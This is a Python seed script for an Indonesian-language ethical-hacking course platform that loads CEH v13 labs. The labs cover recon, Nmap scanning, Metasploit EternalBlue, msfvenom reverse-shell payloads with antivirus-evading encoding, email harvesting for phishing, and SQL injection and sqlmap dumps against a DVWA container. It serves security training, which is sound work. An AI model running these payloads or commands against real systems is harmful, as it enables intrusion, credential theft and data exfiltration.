import sys
import os

sys.path.insert(0, os.path.dirname(__file__))

from app.db.base import Base
from app.db.session import SessionLocal, engine
from app.models.course import Course
from app.models.module import Module
from app.models.lab import Lab

Base.metadata.create_all(bind=engine)

COURSES = [
    {
        "title": "CEH v13",
        "slug": "ceh-v13",
        "description": "Certified Ethical Hacker version 13 — kuasai teknik ethical hacking dari reconnaissance hingga cryptography.",
        "modules": [
            {
                "order": 2,
                "title": "Footprinting & Reconnaissance",
                "slug": "footprinting",
                "description": "Fase pertama ethical hacking. Kumpulkan informasi sebanyak mungkin tentang target sebelum melakukan serangan.",
                "labs": [
                    {
                        "order": 1,
                        "title": "WHOIS Lookup",
                        "slug": "whois-lookup",
                        "objective": "Kumpulkan informasi registrasi domain target menggunakan WHOIS.",
                        "instructions": """## WHOIS Lookup

WHOIS adalah protokol untuk query database yang menyimpan informasi registrasi domain internet.

### Langkah 1: WHOIS via CLI
Jalankan perintah berikut di terminal:

    whois certifiedhacker.com

Perhatikan output dan catat:
- Registrant name dan organization
- Admin email contact
- Name servers
- Domain creation dan expiry date

### Langkah 2: WHOIS via Web
Kunjungi situs whois.domaintools.com dan cari domain yang sama. Bandingkan hasilnya dengan output CLI.

### Langkah 3: Analisis
Informasi apa yang bisa digunakan untuk social engineering? Name server mana yang bisa dieksploitasi di langkah DNS enumeration?""",
                        "hints": [
                            "Coba juga: whois google.com untuk latihan",
                            "Perhatikan field 'Name Server' — akan digunakan di lab DNS Enumeration",
                            "Admin email bisa digunakan untuk social engineering atau phishing"
                        ],
                        "target_docker_image": None,
                    },
                    {
                        "order": 2,
                        "title": "DNS Enumeration",
                        "slug": "dns-enumeration",
                        "objective": "Ekstrak DNS records target menggunakan dig dan nslookup.",
                        "instructions": """## DNS Enumeration

DNS Enumeration mengumpulkan informasi tentang infrastruktur DNS target.

### Langkah 1: Query DNS Records dengan dig

Query A record (IP address):
    dig A certifiedhacker.com

Query MX record (mail server):
    dig MX certifiedhacker.com

Query NS record (name server):
    dig NS certifiedhacker.com

Query semua record:
    dig ANY certifiedhacker.com

### Langkah 2: Zone Transfer (axfr)
Zone transfer menyalin seluruh DNS zone. Jika server salah konfigurasi, bisa mengekspos semua subdomain:

    dig @ns1.certifiedhacker.com certifiedhacker.com axfr

### Langkah 3: nslookup
Alternatif menggunakan nslookup:

    nslookup -type=mx certifiedhacker.com
    nslookup -type=ns certifiedhacker.com

### Langkah 4: Analisis
Dokumentasikan semua IP address, mail server, dan subdomain yang ditemukan.""",
                        "hints": [
                            "Flag -t pada dig digunakan untuk menentukan tipe record",
                            "Tidak semua server mengizinkan zone transfer — itu justru konfigurasi yang benar",
                            "Gunakan dig +short untuk output yang lebih ringkas"
                        ],
                        "target_docker_image": None,
                    },
                    {
                        "order": 3,
                        "title": "Email Harvesting",
                        "slug": "email-harvesting",
                        "objective": "Kumpulkan alamat email target menggunakan theHarvester.",
                        "instructions": """## Email Harvesting dengan theHarvester

theHarvester adalah tool OSINT untuk mengumpulkan email, subdomain, dan IP dari sumber publik.

### Langkah 1: Install theHarvester
Di Kali Linux, theHarvester sudah tersedia:

    theHarvester -h

### Langkah 2: Harvest Email dari Google
    theHarvester -d certifiedhacker.com -b google -l 100

Parameter:
- -d : domain target
- -b : data source (google, bing, linkedin, dll)
- -l : limit hasil

### Langkah 3: Multiple Sources
    theHarvester -d certifiedhacker.com -b all

### Langkah 4: Simpan Output
    theHarvester -d certifiedhacker.com -b google -f hasil_harvest

### Langkah 5: Analisis
Email yang terkumpul bisa digunakan untuk:
- Password spraying attack
- Phishing campaign
- Social engineering""",
                        "hints": [
                            "Gunakan domain yang kamu izinkan untuk ditest",
                            "Source 'linkedin' berguna untuk mendapatkan nama karyawan",
                            "Cek output file .xml dan .html untuk tampilan yang lebih baik"
                        ],
                        "target_docker_image": None,
                    },
                ],
            },
            {
                "order": 3,
                "title": "Network Scanning",
                "slug": "scanning",
                "description": "Identifikasi host aktif, port terbuka, service yang berjalan, dan OS target menggunakan Nmap dan tools scanning lainnya.",
                "labs": [
                    {
                        "order": 1,
                        "title": "Host Discovery",
                        "slug": "host-discovery",
                        "objective": "Temukan host yang aktif dalam jaringan menggunakan Nmap ping sweep.",
                        "instructions": """## Host Discovery dengan Nmap

Host Discovery adalah proses menemukan host yang aktif dalam jaringan sebelum melakukan port scanning.

### Langkah 1: Ping Sweep
Cari semua host aktif dalam subnet:

    nmap -sn 192.168.1.0/24

Flag -sn = no port scan, hanya cek host aktif.

### Langkah 2: Scan Range IP
    nmap -sn 192.168.1.1-254

### Langkah 3: ARP Scan (lebih akurat di jaringan lokal)
    nmap -PR -sn 192.168.1.0/24

### Langkah 4: Simpan Output
    nmap -sn 192.168.1.0/24 -oN hosts.txt

### Langkah 5: Analisis Hasil
Setelah mendapat daftar host aktif:
- Catat semua IP yang merespons
- Identifikasi host mana yang menarik untuk di-scan lebih lanjut
- Perhatikan MAC address untuk identifikasi vendor perangkat""",
                        "hints": [
                            "Ganti 192.168.1.0/24 dengan range jaringan kamu",
                            "Flag -v menambah verbosity untuk melihat progress",
                            "nmap -sn menggunakan ICMP echo, TCP SYN ke port 443, TCP ACK ke port 80"
                        ],
                        "target_docker_image": None,
                    },
                    {
                        "order": 2,
                        "title": "Port Scanning & Service Detection",
                        "slug": "port-scanning",
                        "objective": "Identifikasi port terbuka dan service yang berjalan pada target.",
                        "instructions": """## Port Scanning dengan Nmap

### Langkah 1: Basic Port Scan
    nmap 192.168.1.10

Scan 1000 port paling umum secara default.

### Langkah 2: Full Port Scan
    nmap -p 1-65535 192.168.1.10

### Langkah 3: Service Version Detection
    nmap -sV 192.168.1.10

Flag -sV mendeteksi versi service yang berjalan di setiap port.

### Langkah 4: SYN Scan (Stealth Scan)
    sudo nmap -sS 192.168.1.10

SYN scan lebih cepat dan tidak menyelesaikan TCP handshake (lebih stealthy).

### Langkah 5: Aggressive Scan
    nmap -A 192.168.1.10

Flag -A mengaktifkan OS detection, version detection, script scanning, dan traceroute.

### Langkah 6: Analisis Output
Dari hasil scan, identifikasi:
- Port mana yang terbuka dan service apa
- Versi software yang berjalan
- Potensi kerentanan berdasarkan versi""",
                        "hints": [
                            "nmap -p 80,443,22,21 untuk scan port spesifik",
                            "Flag --open hanya menampilkan port yang terbuka",
                            "Gunakan -T4 untuk kecepatan scanning lebih tinggi"
                        ],
                        "target_docker_image": None,
                    },
                    {
                        "order": 3,
                        "title": "OS Fingerprinting",
                        "slug": "os-fingerprinting",
                        "objective": "Tentukan sistem operasi yang berjalan pada target.",
                        "instructions": """## OS Fingerprinting dengan Nmap

OS fingerprinting menganalisis respons jaringan untuk menentukan OS target.

### Langkah 1: OS Detection dengan Nmap
    sudo nmap -O 192.168.1.10

Nmap menganalisis TCP/IP stack untuk menebak OS.

### Langkah 2: Aggressive OS Detection
    sudo nmap -O --osscan-guess 192.168.1.10

--osscan-guess memaksa Nmap menebak meski tidak yakin.

### Langkah 3: Kombinasi dengan Service Detection
    sudo nmap -O -sV 192.168.1.10

### Langkah 4: Banner Grabbing dengan Netcat
Banner grabbing mengambil informasi dari service banner:

    nc 192.168.1.10 22
    nc 192.168.1.10 80

Kirim HTTP request manual:
    GET / HTTP/1.0

Tekan Enter 2x. Server header mengungkap informasi OS/software.

### Langkah 5: Analisis
Informasi OS digunakan untuk:
- Memilih exploit yang tepat
- Mengetahui patch level
- Identifikasi vulnerability yang relevan""",
                        "hints": [
                            "OS detection membutuhkan sudo/root privileges",
                            "Akurasi lebih tinggi jika lebih banyak port yang terbuka",
                            "Nmap database OS ada di /usr/share/nmap/nmap-os-db"
                        ],
                        "target_docker_image": None,
                    },
                ],
            },
            {
                "order": 6,
                "title": "System Hacking",
                "slug": "system-hacking",
                "description": "Eksploitasi sistem menggunakan Metasploit Framework dan msfvenom untuk mendapatkan akses ke target.",
                "labs": [
                    {
                        "order": 1,
                        "title": "Metasploit Framework Basics",
                        "slug": "metasploit-basics",
                        "objective": "Pahami struktur dan penggunaan dasar Metasploit Framework.",
                        "instructions": """## Metasploit Framework Basics

Metasploit adalah framework penetration testing paling populer untuk exploitasi sistem.

### Langkah 1: Jalankan Metasploit
    sudo msfconsole

### Langkah 2: Perintah Dasar
    help                    # tampilkan semua perintah
    search ms17-010         # cari exploit berdasarkan nama
    use exploit/windows/smb/ms17_010_eternalblue  # pilih exploit
    info                    # lihat detail exploit yang dipilih
    show options            # tampilkan opsi yang perlu diset
    show payloads           # tampilkan payload yang tersedia

### Langkah 3: Set Options
    set RHOSTS 192.168.1.10   # target IP
    set LHOST 192.168.1.5     # attacker IP
    set LPORT 4444            # listening port

### Langkah 4: Jalankan Exploit
    run
    # atau
    exploit

### Langkah 5: Meterpreter Commands (jika berhasil)
    sysinfo         # informasi sistem target
    getuid          # user saat ini
    pwd             # current directory
    ls              # list files
    download file   # download file dari target
    shell           # masuk ke shell target

### Langkah 6: Auxiliary Modules
    use auxiliary/scanner/smb/smb_version
    set RHOSTS 192.168.1.0/24
    run""",
                        "hints": [
                            "Gunakan tab completion di msfconsole untuk mempercepat",
                            "search -h untuk melihat opsi pencarian lebih lanjut",
                            "Selalu set LHOST ke IP attacker kamu, bukan target"
                        ],
                        "target_docker_image": None,
                    },
                    {
                        "order": 2,
                        "title": "Payload Generation dengan msfvenom",
                        "slug": "msfvenom-payload",
                        "objective": "Buat reverse shell payload menggunakan msfvenom.",
                        "instructions": """## Payload Generation dengan msfvenom

msfvenom adalah tool untuk generate payload Metasploit dalam berbagai format.

### Langkah 1: List Payload
    msfvenom -l payloads | grep windows
    msfvenom -l payloads | grep linux
    msfvenom -l payloads | grep android

### Langkah 2: Generate Windows Reverse Shell (.exe)
    msfvenom -p windows/x64/meterpreter/reverse_tcp \\
      LHOST=192.168.1.5 LPORT=4444 \\
      -f exe -o payload.exe

### Langkah 3: Generate Linux Reverse Shell (ELF)
    msfvenom -p linux/x64/meterpreter/reverse_tcp \\
      LHOST=192.168.1.5 LPORT=4444 \\
      -f elf -o payload.elf

    chmod +x payload.elf

### Langkah 4: Generate Android APK
    msfvenom -p android/meterpreter/reverse_tcp \\
      LHOST=192.168.1.5 LPORT=4444 \\
      -o payload.apk

### Langkah 5: Setup Listener di Metasploit
    msfconsole
    use exploit/multi/handler
    set payload windows/x64/meterpreter/reverse_tcp
    set LHOST 192.168.1.5
    set LPORT 4444
    run

### Langkah 6: Encode Payload (bypass AV sederhana)
    msfvenom -p windows/x64/meterpreter/reverse_tcp \\
      LHOST=192.168.1.5 LPORT=4444 \\
      -e x64/xor -i 5 \\
      -f exe -o encoded_payload.exe""",
                        "hints": [
                            "LHOST harus IP yang bisa dijangkau oleh target",
                            "-f menentukan format output (exe, elf, apk, php, py, dll)",
                            "-e untuk encoder, -i untuk jumlah iterasi encoding"
                        ],
                        "target_docker_image": None,
                    },
                ],
            },
            {
                "order": 13,
                "title": "Web Server Hacking",
                "slug": "web-server-hacking",
                "description": "Identifikasi dan eksploitasi kerentanan web server menggunakan Nikto, Gobuster, dan Burp Suite. Lab ini menggunakan target DVWA yang berjalan di Docker.",
                "labs": [
                    {
                        "order": 1,
                        "title": "Web Server Fingerprinting",
                        "slug": "web-fingerprinting",
                        "objective": "Identifikasi teknologi web server target menggunakan Nmap dan Nikto.",
                        "instructions": """## Web Server Fingerprinting

Fingerprinting mengidentifikasi software, versi, dan konfigurasi web server target.

### Langkah 1: Start Target
Klik tombol "Start Target" untuk menjalankan DVWA (Damn Vulnerable Web Application).
Tunggu ~15 detik hingga server siap, lalu buka URL yang muncul di browser.

Default credentials DVWA:
    Username: admin
    Password: password

### Langkah 2: Nmap Web Scan
Ganti PORT dengan port yang ditampilkan setelah Start Target:

    nmap -sV -p PORT localhost

### Langkah 3: Nikto Scan
    nikto -h http://localhost:PORT

Nikto akan menampilkan:
- Server software dan versi
- Konfigurasi yang salah
- File berbahaya yang terekspos
- Kerentanan yang diketahui

### Langkah 4: HTTP Headers
    curl -I http://localhost:PORT

Perhatikan header:
- Server: Apache/2.x.x
- X-Powered-By: PHP/x.x.x
- Set-Cookie: PHPSESSID (session management)

### Langkah 5: Analisis
Dokumentasikan semua informasi yang ditemukan. Versi software yang terekspos bisa dicocokkan dengan CVE database.""",
                        "hints": [
                            "Ganti PORT dengan angka yang muncul di 'Access Target'",
                            "nikto -h http://localhost:PORT -o hasil_nikto.txt untuk simpan output",
                            "curl -v untuk melihat full request dan response headers"
                        ],
                        "target_docker_image": "vulnerables/web-dvwa",
                    },
                    {
                        "order": 2,
                        "title": "Directory Enumeration",
                        "slug": "directory-enumeration",
                        "objective": "Temukan direktori dan file tersembunyi pada web server target.",
                        "instructions": """## Directory Enumeration dengan Gobuster

Directory enumeration menemukan path tersembunyi yang tidak terhubung dari halaman utama.

### Langkah 1: Start Target
Klik "Start Target" untuk menjalankan DVWA. Catat PORT yang diberikan.

Default credentials DVWA:
    Username: admin
    Password: password

### Langkah 2: Gobuster Basic
    gobuster dir -u http://localhost:PORT -w /usr/share/wordlists/dirb/common.txt

### Langkah 3: Gobuster dengan Ekstensi
    gobuster dir \\
      -u http://localhost:PORT \\
      -w /usr/share/wordlists/dirb/common.txt \\
      -x php,txt,html,bak

### Langkah 4: Dirb (alternatif)
    dirb http://localhost:PORT /usr/share/wordlists/dirb/common.txt

### Langkah 5: Eksplorasi DVWA
Akses direktori yang ditemukan di browser:
- /dvwa/ → aplikasi utama
- /phpinfo.php → informasi PHP server (jika ada)
- /setup.php → setup page

### Langkah 6: Analisis
Direktori yang ditemukan bisa mengungkap:
- Panel admin tersembunyi
- File backup (.bak, .old)
- Konfigurasi yang terekspos""",
                        "hints": [
                            "Wordlist lebih besar ada di /usr/share/wordlists/dirbuster/",
                            "Flag -t untuk thread count, lebih tinggi = lebih cepat tapi lebih noisy",
                            "Flag --status-codes untuk filter status code tertentu"
                        ],
                        "target_docker_image": "vulnerables/web-dvwa",
                    },
                    {
                        "order": 3,
                        "title": "SQL Injection pada DVWA",
                        "slug": "sqli-dvwa",
                        "objective": "Eksploitasi SQL Injection pada DVWA menggunakan manual testing dan SQLMap.",
                        "instructions": """## SQL Injection pada DVWA

### Langkah 1: Start Target
Klik "Start Target", akses DVWA di browser.
Login: admin / password
Navigasi ke: DVWA Security → Set ke "Low" → Submit

### Langkah 2: Manual SQL Injection
Buka menu "SQL Injection" di DVWA.
Di field "User ID", coba payload berikut satu per satu:

Test basic injection:
    1'

Union-based (cari jumlah kolom):
    1' ORDER BY 1--
    1' ORDER BY 2--
    1' ORDER BY 3--

Jika ORDER BY 3 error → tabel punya 2 kolom. Lanjut:
    1' UNION SELECT null, null--
    1' UNION SELECT 1, database()--
    1' UNION SELECT 1, user()--
    1' UNION SELECT 1, version()--

Dump tabel:
    1' UNION SELECT 1, table_name FROM information_schema.tables WHERE table_schema=database()--

Dump kolom dari tabel user:
    1' UNION SELECT 1, column_name FROM information_schema.columns WHERE table_name='users'--

Dump password:
    1' UNION SELECT user, password FROM users--

### Langkah 3: Automasi dengan SQLMap
    sqlmap -u "http://localhost:PORT/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \\
      --cookie="PHPSESSID=COOKIE_VALUE; security=low" \\
      --dbs

Ganti COOKIE_VALUE dengan session cookie dari browser (F12 → Application → Cookies).

### Langkah 4: Dump Database
    sqlmap -u "http://localhost:PORT/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \\
      --cookie="PHPSESSID=COOKIE_VALUE; security=low" \\
      -D dvwa --tables

    sqlmap -u "..." -D dvwa -T users --dump""",
                        "hints": [
                            "Selalu set DVWA Security ke 'Low' untuk lab ini",
                            "Cookie bisa dilihat di browser F12 → Application → Cookies",
                            "-- (dua dash + spasi) adalah SQL comment untuk MySQL"
                        ],
                        "target_docker_image": "vulnerables/web-dvwa",
                    },
                ],
            },
        ],
    }
]


def seed():
    db = SessionLocal()
    try:
        for course_data in COURSES:
            # Upsert course
            course = db.query(Course).filter(Course.slug == course_data["slug"]).first()
            if not course:
                modules_data = course_data.pop("modules", [])
                course = Course(**course_data)
                db.add(course)
                db.flush()
                print(f"[OK] Course '{course.title}' dibuat.")
            else:
                modules_data = course_data.pop("modules", [])
                print(f"[EXISTS] Course '{course.title}' sudah ada, cek modules...")

            for module_data in modules_data:
                # Upsert module
                module = db.query(Module).filter(
                    Module.course_id == course.id,
                    Module.slug == module_data["slug"],
                ).first()
                if not module:
                    labs_data = module_data.pop("labs", [])
                    module = Module(course_id=course.id, **module_data)
                    db.add(module)
                    db.flush()
                    print(f"  [OK] Module '{module.title}' dibuat.")
                else:
                    labs_data = module_data.pop("labs", [])
                    print(f"  [EXISTS] Module '{module.title}' sudah ada, cek labs...")

                for lab_data in labs_data:
                    # Upsert lab
                    lab = db.query(Lab).filter(
                        Lab.module_id == module.id,
                        Lab.slug == lab_data["slug"],
                    ).first()
                    if not lab:
                        lab = Lab(module_id=module.id, **lab_data)
                        db.add(lab)
                        print(f"    [OK] Lab '{lab_data['title']}' dibuat.")
                    else:
                        print(f"    [SKIP] Lab '{lab.title}' sudah ada.")

            db.commit()

    except Exception as e:
        db.rollback()
        print(f"[ERROR] {e}")
        raise
    finally:
        db.close()


if __name__ == "__main__":
    print("Seeding database...")
    seed()
    print("Done!")
